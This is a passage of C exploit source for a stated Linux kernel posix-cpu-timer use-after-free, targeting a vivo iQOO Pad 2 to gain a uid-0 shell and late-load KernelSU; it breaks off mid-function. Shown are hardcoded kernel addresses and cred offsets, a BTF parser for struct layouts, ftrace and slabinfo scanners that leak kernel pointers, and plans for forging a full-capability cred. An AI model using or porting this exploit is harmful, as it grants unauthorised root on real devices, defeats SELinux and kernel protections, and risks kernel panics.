/*
 * CVE-2026-98260 posix cpu timers: uid-0 shell + KernelSU late-load
 * Target : vivo iQOO Pad 2 (iPA2453 / DPD2345), firmware 16.2.11.5
 * Kernel : 6.1.172-android14-11-maybe-dirty
 * SELinux: Enforcing
 * Patches: absent
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 *
 * Adapted from woshigenm/CVE-2026-98260 (MIT) and the other 98260 ports.
 * The trigger, slab layout and offsets are the same; the do_timer_create
 * call site and the tracefs event ids are per-build and are re-derived here.
 *
 * Two endgames:
 *
 *   default / shell / verify
 *     One zero write to the child's real cred clears uid/gid.  The child
 *     calls setuid(0) and execs sh -> uid 0 in u:r:shell:s0.  This is a
 *     shell-domain root with only the bounding-set capabilities.
 *
 *   fake
 *     Point task->cred at a fake full-capability cred in the reclaimed
 *     order-1 page, then fix uid/gid.  The child forks a worker; fork's
 *     prepare_creds() normalizes cred/real_cred and allocates a real SELinux
 *     blob.  The worker execs ksud late-load, which resolves the installed
 *     manager's libksud.so and loads the matching android14-6.1 module.
 *     The parent exits once the handoff is verified, closing the socket
 *     buffers that held the fake cred page.
 *
 * The trigger leaves a stale timerqueue node behind whenever a plant wins the
 * UAF but the spray fails to reclaim the page: the zombie is then held on
 * purpose and the run exits non-zero, because reaping an uncontrolled node
 * panics this kernel.  Reboot is the only cleanup for that case; a run that
 * fails without holding a node simply exits and can be retried as-is.  Event
 * ids and the linear-map base are discovered at runtime; the tracefs metadata
 * files are not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/utsname.h>
#include <sys/stat.h>

#define TR "/sys/kernel/tracing"

/*
 * tracefs is mounted in different places depending on the vendor image.
 * The prefix is resolved once at start-up, so a device that only exposes
 * /sys/kernel/debug/tracing still works instead of failing on the first
 * trace read.
 */
static char g_trbuf[64] = TR;

static const char *trf(const char *rel)
{
    static char buf[256];

    snprintf(buf, sizeof(buf), "%s/%s", g_trbuf, rel);
    return buf;
}
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define PAGE 4096UL
#define SOCKBUF 8192
#define MIN_PAGE_PAIRS 64

/* ---- per-build constants -----------------------------------------------
 *
 * Everything below describes one kernel image.  Porting to another build
 * means re-deriving all four groups:
 *   - static addresses  = /proc/kallsyms minus slide,
 *                         slide = _text - KIMAGE_TEXT_BASE
 *   - struct offsets    = /sys/kernel/btf/vmlinux
 *   - call-site low21   = disassemble the extracted arm64 Image and read the
 *                         return site of the alloc call, then confirm it
 *                         against a live ftrace capture
 *   - tracefs event ids = image properties too, but they are discovered at
 *                         run time and never hardcoded here
 *
 * The static column is only valid while KIMAGE_TEXT_BASE keeps its default;
 * g_slide is measured at run time from the timer alloc site, so a different
 * link base shifts every static address consistently and cancels out.
 */

/* do_timer_create's kmem_cache_alloc return-site (iPA2453 build). */
#define STATIC_TIMER_SITE 0xffffffc0081a2f44ULL
#define TIMER_SITE_LOW21 0x1a2f44ULL
#define TIMER_ALLOC 0x108ULL

/*
 * cred_jar on this build: the slab object is 0xc0 (HWCACHE aligned) and the
 * requested size is either 0xb0 or 0xb8 depending on how the vendor patched
 * struct cred.  Both are accepted at scan time so the profile does not have
 * to guess; the object size is additionally confirmed from /proc/slabinfo at
 * run time (see slab_object_size) and the built-in value is only a fallback.
 */
#define CRED_REQ_A 0xb0ULL
#define CRED_REQ_B 0xb8ULL
#define CRED_ALLOC 0xc0ULL

/* Link-time addresses (embedded kallsyms minus the KASLR slide). */
#define SELINUX_STATE_STATIC 0xffffffc00a58c468ULL
#define PANIC_ON_WARN_STATIC 0xffffffc00a1fac0cULL

/*
 * cred layout fallback.  This device asks the kernel for a 0xb8 byte
 * struct cred, and the vivo 6.1.145 chain that is verified working on
 * PD2571 uses that same layout: the 4-byte atomic_t usage at offset 0 is
 * followed by 4 bytes of padding, so uid sits at 0x8, securebits at 0x28
 * and the capability words at 0x2c..0x4c.  euid therefore lands in the
 * upper half of the word that carries the rb_left target and needs its own
 * zero plant (CRED_EUID_OFF).
 *
 * These are only the fallback for the case where /sys/kernel/btf/vmlinux
 * cannot be read.  When it can be read, every offset comes from the
 * running kernel instead.
 */
#define CRED_UID_OFF 0x8ULL
#define CRED_EUID_OFF 0x18ULL
#define CRED_EGID_OFF 0x1cULL
#define CRED_FSUID_OFF 0x20ULL
#define CRED_FSGID_OFF 0x24ULL
#define CRED_SECUREBITS_OFF 0x28ULL

/* task_struct layout (BTF). */
#define OFF_TASK_CRED 0x838ULL
#define COPY_PROCESS_LOW21 0xada88ULL
#define TASK_ALLOC_BYTES 0x1500ULL
#define FULLCAP 0x1ffffffffffULL

/* cred internal offsets (BTF).  The CVE primitive is an 8-byte store, so
 * these must land on the exact field: writing one word too early here makes
 * cap_inheritable invalid and execve() returns EINVAL before anything runs.
 * On this build the caps are 8-byte aligned at 0x2c..0x4c, right above the
 * 4-byte securebits field. */
#define OFF_CRED_CAP_INH 0x2cULL
#define OFF_CRED_CAP_PERM 0x34ULL
#define OFF_CRED_CAP_EFF 0x3cULL
#define OFF_CRED_CAP_BSET 0x44ULL
#define OFF_CRED_CAP_AMB 0x4cULL
#define OFF_CRED_SECURITY 0x78ULL
#define OFF_CRED_USER 0x80ULL
#define OFF_CRED_USER_NS 0x88ULL
#define OFF_CRED_UCOUNTS 0x90ULL
#define OFF_CRED_GROUP_INFO 0x98ULL
#define CRED_SIZE 0xb8ULL

/* Link-time symbols for the fake cred's refcounted sub-objects. */
#define ROOT_USER_STATIC 0xffffffc00a221088ULL
#define INIT_USER_NS_STATIC 0xffffffc00a220df0ULL
#define INIT_UCOUNTS_STATIC 0xffffffc00a222938ULL
#define INIT_GROUPS_STATIC 0xffffffc00a2223a8ULL
#define SELINUX_BLOB_OFF 0x0ULL
#define SELINUX_SID_KERNEL 1U /* selinux_init writes osid/sid=1/1 */

/* One timer/task allocation path on this image; keep the second slot compatible. */
#define STATIC_TIMER_SITE_2 0xffffffc0081a2f44ULL
#define TIMER_SITE_LOW21_2 0x1a2f44ULL
#define COPY_PROCESS_LOW21_2 0xada88ULL
static int g_timer_site_kind = 0;

/* vivo vr.ko: __tracepoint_sys_exit, funcs at +0x40 on this ABI.  Layout
 * confirmed two ways: BTF (name@0x00 ... funcs@0x40) and the Image itself
 * (the +0x00 qword points at the "sys_exit" string, +0x40 is the only NULL
 * callback slot).  A newer kernel that grows another member before funcs
 * shifts this -- re-check against BTF after any kernel bump. */
#define TP_STATIC 0xffffffc00a3c9ec0ULL
#define TP_FUNCS_OFF 0x40ULL
#define KSU_PKG "me.weishu.kernelsu"

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_rel_static, g_rel_off;
static int g_rel_mode;
static unsigned long long g_slide;
static int g_held;
static int g_fake_stage;
static int g_full_shell;
static int g_root_ok;
static int g_diag;
static unsigned long long g_child_task;
static unsigned g_t_page_alloc, g_t_page_free;
/* cred_jar object size, confirmed from /proc/slabinfo at start-up. */
static unsigned long long g_cred_alloc = CRED_ALLOC;
static unsigned long long g_cred_req_seen;


static void logf(const char *fmt, ...);
/* ===================== runtime BTF layout ===================== */

/*
 * The kernel ships its own type information at /sys/kernel/btf/vmlinux.
 * Reading struct cred and struct task_struct straight out of it removes the
 * last guesswork from the profile: every offset the fake cred depends on is
 * taken from the running kernel instead of from a hand-derived table.
 *
 * This matters because the struct cred layout is not a constant across
 * kernel families.  Upstream keeps a 4 byte secure_keyring (or padding)
 * between usage and uid, so uid sits at +0x8, securebits at +0x28 and the
 * capability words at +0x2c..+0x4c.  A profile that puts the capability
 * words at +0x28 writes FULLCAP over securebits instead, which sets
 * SECBIT_NOROOT and leaves every capability at 1: the child then looks like
 * uid 0 but cannot do anything, and execve() refuses to run it.
 */

#define BTF_MAGIC 0xeb9fU

enum btf_kind {
    BTF_KIND_INT = 1, BTF_KIND_PTR = 2, BTF_KIND_ARRAY = 3,
    BTF_KIND_STRUCT = 4, BTF_KIND_UNION = 5, BTF_KIND_ENUM = 6,
    BTF_KIND_FWD = 7, BTF_KIND_TYPEDEF = 8, BTF_KIND_VOLATILE = 9,
    BTF_KIND_CONST = 10, BTF_KIND_RESTRICT = 11, BTF_KIND_FUNC = 12,
    BTF_KIND_FUNC_PROTO = 13, BTF_KIND_VAR = 14, BTF_KIND_DATASEC = 15,
    BTF_KIND_FLOAT = 16, BTF_KIND_DECL_TAG = 17, BTF_KIND_TYPE_TAG = 18,
    BTF_KIND_ENUM64 = 19
};

struct btf_file
{
    unsigned char *base;
    size_t size;
    const char *strs;
    size_t strs_len;
    const unsigned char *types;
    size_t types_len;
};

static unsigned btf_u32(const unsigned char *p)
{
    unsigned v;

    memcpy(&v, p, 4);
    return v;
}

static int btf_open(struct btf_file *b)
{
    int fd;
    struct stat st;
    ssize_t got = 0;
    unsigned magic, hdr_len, type_off, type_len, str_off, str_len;

    memset(b, 0, sizeof(*b));
    fd = open("/sys/kernel/btf/vmlinux", O_RDONLY);
    if (fd < 0)
        return -1;
    if (fstat(fd, &st) || st.st_size < 28)
    {
        close(fd);
        return -1;
    }
    b->base = malloc((size_t)st.st_size);
    if (!b->base)
    {
        close(fd);
        return -1;
    }
    while (got < st.st_size)
    {
        ssize_t r = read(fd, b->base + got, (size_t)st.st_size - got);

        if (r <= 0)
            break;
        got += r;
    }
    close(fd);
    if (got < 28)
        goto fail;
    b->size = (size_t)got;
    /* struct btf_header { __u16 magic; __u8 version; __u8 flags;
     * __u32 hdr_len, type_off, type_len, str_off, str_len; } */
    magic = btf_u32(b->base) & 0xffff;
    hdr_len = btf_u32(b->base + 4);
    type_off = btf_u32(b->base + 8);
    type_len = btf_u32(b->base + 12);
    str_off = btf_u32(b->base + 16);
    str_len = btf_u32(b->base + 20);
    if (magic != BTF_MAGIC || b->base[2] != 1)
        goto fail;
    if ((size_t)hdr_len + type_off + type_len > b->size)
        goto fail;
    if ((size_t)hdr_len + str_off + str_len > b->size)
        goto fail;
    b->types = b->base + hdr_len + type_off;
    b->types_len = type_len;
    b->strs = (const char *)(b->base + hdr_len + str_off);
    b->strs_len = str_len;
    return 0;
fail:
    free(b->base);
    memset(b, 0, sizeof(*b));
    return -1;
}

static void btf_close(struct btf_file *b)
{
    free(b->base);
    memset(b, 0, sizeof(*b));
}

static const char *btf_str(const struct btf_file *b, unsigned off)
{
    if (off >= b->strs_len)
        return "";
    return b->strs + off;
}

static unsigned btf_kind_of(unsigned info)
{
    return (info >> 24) & 0x1f;
}

static unsigned btf_vlen_of(unsigned info)
{
    return info & 0xffff;
}

/* Bytes a type adds after its 12 byte header. */
static size_t btf_kind_extra(unsigned kind, unsigned vlen)
{
    switch (kind)
    {
    case BTF_KIND_INT:
        return 4;
    case BTF_KIND_PTR:
    case BTF_KIND_FWD:
    case BTF_KIND_TYPEDEF:
    case BTF_KIND_VOLATILE:
    case BTF_KIND_CONST:
    case BTF_KIND_RESTRICT:
    case BTF_KIND_FUNC:
    case BTF_KIND_FLOAT:
    case BTF_KIND_TYPE_TAG:
        return 0;
    case BTF_KIND_ARRAY:
        return 12;
    case BTF_KIND_STRUCT:
    case BTF_KIND_UNION:
        return (size_t)vlen * 12;
    case BTF_KIND_ENUM:
    case BTF_KIND_FUNC_PROTO:
        return (size_t)vlen * 8;
    case BTF_KIND_VAR:
        return 4;
    case BTF_KIND_DATASEC:
    case BTF_KIND_ENUM64:
        return (size_t)vlen * 12;
    case BTF_KIND_DECL_TAG:
        return 8;
    default:
        return 0;
    }
}

/* The type header with the given id (ids are 1 based ordinals). */
static const unsigned char *btf_type_by_id(const struct btf_file *b, unsigned id)
{
    size_t off = 0;
    unsigned cur = 1;

    while (off + 12 <= b->types_len)
    {
        const unsigned char *t = b->types + off;
        unsigned info = btf_u32(t + 4);

        if (cur == id)
            return t;
        off += 12 + btf_kind_extra(btf_kind_of(info), btf_vlen_of(info));
        cur++;
    }
    return NULL;
}

/* Search the members of a struct/union, following anonymous members. */
static int btf_scan_members(const struct btf_file *b, const unsigned char *t,
                            const char *member, unsigned *out_off, int depth)
{
    unsigned info = btf_u32(t + 4);
    unsigned vlen = btf_vlen_of(info);
    unsigned kind = btf_kind_of(info);
    const unsigned char *m = t + 12;
    unsigned i;

    if (kind != BTF_KIND_STRUCT && kind != BTF_KIND_UNION)
        return -1;
    for (i = 0; i < vlen; i++, m += 12)
    {
        const char *mn = btf_str(b, btf_u32(m));
        unsigned moff = btf_u32(m + 8) / 8;
        unsigned mid = btf_u32(m + 4);

        if (!strcmp(mn, member))
        {
            *out_off = moff;
            return 0;
        }
        if (depth > 0 && mn[0] == '\0')
        {
            const unsigned char *sub = btf_type_by_id(b, mid);

            if (sub && !btf_scan_members(b, sub, member, out_off, depth - 1))
                return 0;
        }
    }
    return -1;
}

/* Byte offset of a named member of a named struct, -1 when absent. */
static int btf_member_off(const struct btf_file *b, const char *type_name,
                           const char *member, unsigned *out_off)
{
    size_t off = 0;

    while (off + 12 <= b->types_len)
    {
        const unsigned char *t = b->types + off;
        unsigned info = btf_u32(t + 4);
        const char *nm = btf_str(b, btf_u32(t));

        if ((btf_kind_of(info) == BTF_KIND_STRUCT ||
             btf_kind_of(info) == BTF_KIND_UNION) &&
            !strcmp(nm, type_name))
            return btf_scan_members(b, t, member, out_off, 2);
        off += 12 + btf_kind_extra(btf_kind_of(info), btf_vlen_of(info));
    }
    return -1;
}

/* Look up a member under any of several possible names. */
static int btf_member_off_any(const struct btf_file *b, const char *type_name,
                               const char *const *names, int nnames,
                               unsigned *out_off)
{
    int i;

    for (i = 0; i < nnames; i++)
        if (!btf_member_off(b, type_name, names[i], out_off))
            return 0;
    return -1;
}

/* Size in bytes of a named struct, 0 when absent. */
static unsigned btf_struct_size(const struct btf_file *b, const char *type_name)
{
    size_t off = 0;

    while (off + 12 <= b->types_len)
    {
        const unsigned char *t = b->types + off;
        unsigned info = btf_u32(t + 4);
        const char *nm = btf_str(b, btf_u32(t));

        if ((btf_kind_of(info) == BTF_KIND_STRUCT ||
             btf_kind_of(info) == BTF_KIND_UNION) &&
            !strcmp(nm, type_name))
            return btf_u32(t + 8);
        off += 12 + btf_kind_extra(btf_kind_of(info), btf_vlen_of(info));
    }
    return 0;
}
/* ===================== runtime layout ===================== */

/*
 * Everything the fake cred depends on, resolved from the running kernel.
 *
 * The compiled-in values are only a fallback.  The struct cred layout is
 * not a constant across kernel families: upstream keeps a 4 byte
 * secure_keyring (or padding) between usage and uid, so uid sits at +0x8,
 * securebits at +0x28 and the capability words at +0x2c..+0x4c.  A profile
 * that puts the capability words at +0x28 writes FULLCAP over securebits
 * instead, which sets SECBIT_NOROOT and leaves every capability at 1 --
 * the child then looks like uid 0 but cannot do anything, and execve()
 * fails.
 *
 * That is exactly what happened on the iPA2453: the copied community
 * profile for "6.1-android14-11" describes the Pixel GKI build, while this
 * vivo kernel asks for a 0xb8 byte struct cred, which is the other family.
 *
 * So the offsets are read out of /sys/kernel/btf/vmlinux at run time.  A
 * field the kernel does not have is not written at all.
 */

#define LAY_NONE 0xffffffffu

struct cred_layout
{
    unsigned uid_off, euid_off, egid_off, fsuid_off, fsgid_off;
    unsigned securebits_off;
    unsigned cap_inh, cap_perm, cap_eff, cap_bset, cap_amb;
    unsigned security_off, user_off, userns_off, ucounts_off, group_off;
    unsigned cred_size;
    unsigned task_cred_off;
    unsigned timer_node_off;
    int from_btf;
};

/* The fallback: what the vivo 6.1.145 chain that is verified working on
 * PD2571 uses.  This device asks the kernel for the same 0xb8 byte
 * struct cred, so the fallback matches this kernel. */
static struct cred_layout g_lay = {
    .uid_off = CRED_UID_OFF,
    .euid_off = CRED_EUID_OFF,
    .egid_off = CRED_EGID_OFF,
    .fsuid_off = CRED_FSUID_OFF,
    .fsgid_off = CRED_FSGID_OFF,
    .securebits_off = CRED_SECUREBITS_OFF,
    .cap_inh = OFF_CRED_CAP_INH,
    .cap_perm = OFF_CRED_CAP_PERM,
    .cap_eff = OFF_CRED_CAP_EFF,
    .cap_bset = OFF_CRED_CAP_BSET,
    .cap_amb = OFF_CRED_CAP_AMB,
    .security_off = OFF_CRED_SECURITY,
    .user_off = OFF_CRED_USER,
    .userns_off = OFF_CRED_USER_NS,
    .ucounts_off = OFF_CRED_UCOUNTS,
    .group_off = OFF_CRED_GROUP_INFO,
    .cred_size = CRED_SIZE,
    .task_cred_off = OFF_TASK_CRED,
    .timer_node_off = 0x78,
    .from_btf = 0
};

static void layout_clear(struct cred_layout *L)
{
    memset(L, 0, sizeof(*L));
    L->uid_off = L->euid_off = L->egid_off = LAY_NONE;
    L->fsuid_off = L->fsgid_off = L->securebits_off = LAY_NONE;
    L->cap_inh = L->cap_perm = L->cap_eff = LAY_NONE;
    L->cap_bset = L->cap_amb = LAY_NONE;
    L->security_off = L->user_off = L->userns_off = LAY_NONE;
    L->ucounts_off = L->group_off = LAY_NONE;
    L->cred_size = L->task_cred_off = L->timer_node_off = LAY_NONE;
}

/* Fill the layout from the kernel's own BTF.  Fields the kernel does not
 * have are left as LAY_NONE and are then not written.  Returns 0 when the
 * offsets the exploit cannot do without were found. */
static int btf_fill_layout(struct cred_layout *L)
{
    struct btf_file b;
    unsigned o;
    int miss_cred = 0, miss_task = 0;

    if (btf_open(&b))
        return -1;
    layout_clear(L);

#define BTF_REQ(type, member, field, miss)          \
    do                                                 \
    {                                                  \
        if (btf_member_off(&b, type, member, &o))      \
            miss++;                                    \
        else                                           \
            L->field = o;                              \
    } while (0)

    BTF_REQ("cred", "uid", uid_off, miss_cred);
    BTF_REQ("cred", "euid", euid_off, miss_cred);
    BTF_REQ("cred", "egid", egid_off, miss_cred);
    BTF_REQ("cred", "fsuid", fsuid_off, miss_cred);
    BTF_REQ("cred", "fsgid", fsgid_off, miss_cred);
    BTF_REQ("cred", "securebits", securebits_off, miss_cred);
    BTF_REQ("cred", "cap_inheritable", cap_inh, miss_cred);
    BTF_REQ("cred", "cap_permitted", cap_perm, miss_cred);
    BTF_REQ("cred", "cap_effective", cap_eff, miss_cred);
    BTF_REQ("cred", "cap_bset", cap_bset, miss_cred);
    BTF_REQ("cred", "cap_ambient", cap_amb, miss_cred);
    BTF_REQ("cred", "security", security_off, miss_cred);
    BTF_REQ("cred", "user", user_off, miss_cred);
    BTF_REQ("cred", "user_ns", userns_off, miss_cred);
    BTF_REQ("cred", "ucounts", ucounts_off, miss_cred);
    BTF_REQ("cred", "group_info", group_off, miss_cred);
    BTF_REQ("task_struct", "cred", task_cred_off, miss_task);
    /*
     * The rb_node inside struct k_itimer is called "it" on the 6.x
     * kernels and "node" on some vendor builds; take whichever this
     * kernel has.  Getting this wrong would move the fake cred by
     * 0x78 bytes and every write would land in the wrong place.
     */
    {
        static const char *const names[] = {"it", "node"};

        if (btf_member_off_any(&b, "k_itimer", names, 2, &o))
            miss_cred++;
        else
            L->timer_node_off = o;
    }

    L->cred_size = btf_struct_size(&b, "cred");
    L->from_btf = 1;
    btf_close(&b);
#undef BTF_REQ
    /* The capability words and the uid are the ones the exploit cannot do
     * without; a missing keyring field only means that field is not
     * written. */
    if (miss_task || L->uid_off == LAY_NONE || L->euid_off == LAY_NONE ||
        L->cap_eff == LAY_NONE)
        return -1;
    return 0;
}

/*
 * A layout that does not have this shape cannot be used: the capability
 * words have to sit above securebits, otherwise FULLCAP lands on
 * securebits and the child loses every capability.  Refuse instead of
 * writing a broken cred.
 */
static int layout_sane(const struct cred_layout *L)
{
    unsigned c[5];
    int i;

    c[0] = L->cap_inh;
    c[1] = L->cap_perm;
    c[2] = L->cap_eff;
    c[3] = L->cap_bset;
    c[4] = L->cap_amb;
    if (L->uid_off == LAY_NONE || L->euid_off == LAY_NONE ||
        L->securebits_off == LAY_NONE)
        return 0;
    if (!(L->uid_off < L->euid_off && L->euid_off < L->securebits_off &&
          L->securebits_off < L->cap_inh))
        return 0;
    for (i = 0; i < 5; i++)
        if (c[i] == LAY_NONE || (i && c[i] <= c[i - 1]))
            return 0;
    return 1;
}

static void btf_dump_layout(const struct cred_layout *L, const char *tag)
{
    logf("[%s] uid=%#x euid=%#x egid=%#x fsuid=%#x fsgid=%#x securebits=%#x\n",
         tag, L->uid_off, L->euid_off, L->egid_off, L->fsuid_off,
         L->fsgid_off, L->securebits_off);
    logf("[%s] cap=%#x/%#x/%#x/%#x/%#x\n", tag, L->cap_inh, L->cap_perm,
         L->cap_eff, L->cap_bset, L->cap_amb);
    logf("[%s] user=%#x userns=%#x ucounts=%#x group=%#x security=%#x\n",
         tag, L->user_off, L->userns_off, L->ucounts_off, L->group_off,
         L->security_off);
    logf("[%s] cred_size=%#x task_cred_off=%#x timer_node_off=%#x\n", tag,
         L->cred_size, L->task_cred_off, L->timer_node_off);
}

/*
 * The two known struct cred families.  They differ in the width of the
 * usage/secure_keyring prefix and in where the capability words sit, and
 * they have different sizes, so the size the kernel asks for in the kmem
 * trace identifies the family even when BTF is not readable.
 *
 *   0xb0: 6.1-android14-11 as shipped on the Pixel GKI
 *   0xb8: what the vivo 6.1.145 chain that is verified working uses
 */
struct layout_set
{
    unsigned cred_size;
    unsigned uid_off, euid_off, egid_off, fsuid_off, fsgid_off;
    unsigned securebits_off;
    unsigned cap_inh, cap_perm, cap_eff, cap_bset, cap_amb;
    unsigned security_off, user_off, userns_off, ucounts_off, group_off;
};

static const struct layout_set g_layouts[] = {
    { 0xb0, 0x4, 0x14, 0x18, 0x1c, 0x20, 0x24,
      0x28, 0x30, 0x38, 0x40, 0x48,
      0x78, 0x80, 0x88, 0x90, 0x98 },
    { 0xb8, 0x8, 0x18, 0x1c, 0x20, 0x24, 0x28,
      0x2c, 0x34, 0x3c, 0x44, 0x4c,
      0x78, 0x80, 0x88, 0x90, 0x98 },
};

static const struct layout_set *layout_for_size(unsigned long long sz)
{
    size_t i;

    for (i = 0; i < sizeof(g_layouts) / sizeof(g_layouts[0]); i++)
        if (g_layouts[i].cred_size == sz)
            return &g_layouts[i];
    return NULL;
}

static void layout_apply(const struct layout_set *s)
{
    g_lay.uid_off = s->uid_off;
    g_lay.euid_off = s->euid_off;
    g_lay.egid_off = s->egid_off;
    g_lay.fsuid_off = s->fsuid_off;
    g_lay.fsgid_off = s->fsgid_off;
    g_lay.securebits_off = s->securebits_off;
    g_lay.cap_inh = s->cap_inh;
    g_lay.cap_perm = s->cap_perm;
    g_lay.cap_eff = s->cap_eff;
    g_lay.cap_bset = s->cap_bset;
    g_lay.cap_amb = s->cap_amb;
    g_lay.security_off = s->security_off;
    g_lay.user_off = s->user_off;
    g_lay.userns_off = s->userns_off;
    g_lay.ucounts_off = s->ucounts_off;
    g_lay.group_off = s->group_off;
    g_lay.cred_size = s->cred_size;
}


static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

static void logf(const char *fmt, ...)
{
    va_list ap;
    char buf[1024];
    int saved_errno = errno;

    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    fputs(buf, stdout);
    fflush(stdout);
    errno = saved_errno;
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static void pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        wr(trf("events/kmem/rss_stat/trigger"), evs[i]);
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), "%s/per_cpu/cpu%d/trace_pipe_raw", g_trbuf, cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(trf("tracing_on"), "0");
    wr(trf("trace"), "\n");
    drain_cpu(g_cpu);
    wr(trf("tracing_on"), "1");
}
static void trace_stop(void) { wr(trf("tracing_on"), "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), "%s/per_cpu/cpu%d/trace_pipe_raw", g_trbuf, cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        {
            unsigned long long low = site & 0x1fffffULL;
            if (low != TIMER_SITE_LOW21 && low != TIMER_SITE_LOW21_2)
                continue;
            if (!cnt && !first_site) g_timer_site_kind = (low == TIMER_SITE_LOW21) ? 0 : 1;
        }
        ptr = u64(b, i + 8);
        if (u64(b, i + 16) != TIMER_ALLOC ||
            u64(b, i + 24) != TIMER_ALLOC || !is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    return cnt;
}

/*
 * Object size of a named slab cache, read from /proc/slabinfo.  The cred_jar
 * object size decides whether the kmem trace filter matches the real cred
 * allocation, so it is read from the running kernel instead of being trusted
 * blindly.  Returns 0 when the cache is unknown.
 */
static unsigned long long slab_object_size(const char *name)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char ln[256];
    unsigned long long r = 0;

    if (!f)
        return 0;
    while (fgets(ln, sizeof(ln), f))
    {
        unsigned a, t, sz, ops, pps;

        if (strncmp(ln, name, strlen(name)))
            continue;
        if (sscanf(ln, "%*s %u %u %u %u %u", &a, &t, &sz, &ops, &pps) == 5)
            r = sz;
        break;
    }
    fclose(f);
    return r;
}

/* posix_timers_cache active object count, used by the PCP reclaim path. */
static long slab_active(void)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char ln[256];
    long r = -1;

    if (!f)
        return -1;
    while (fgets(ln, sizeof(ln), f))
    {
        unsigned a, t, sz, ops, pps;

        if (strncmp(ln, "posix_timers_cache", 18))
            continue;
        if (sscanf(ln, "posix_timers_cache %u %u %u %u %u",
                   &a, &t, &sz, &ops, &pps) == 5)
            r = (long)a;
        break;
    }
    fclose(f);
    return r;
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64(b, i);
        if (!is_kernel_ptr(ptr) || u64(b, i + 16) != g_cred_alloc)
            continue;
        /* The requested size differs between vendor builds (0xb0 vs 0xb8);
         * accept either so the profile does not depend on that guess. */
        if (u64(b, i + 8) != CRED_REQ_A && u64(b, i + 8) != CRED_REQ_B)
            continue;
        g_cred_req_seen = u64(b, i + 8);
        site = u64(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        {
            unsigned long long low = site & 0x1fffffULL;
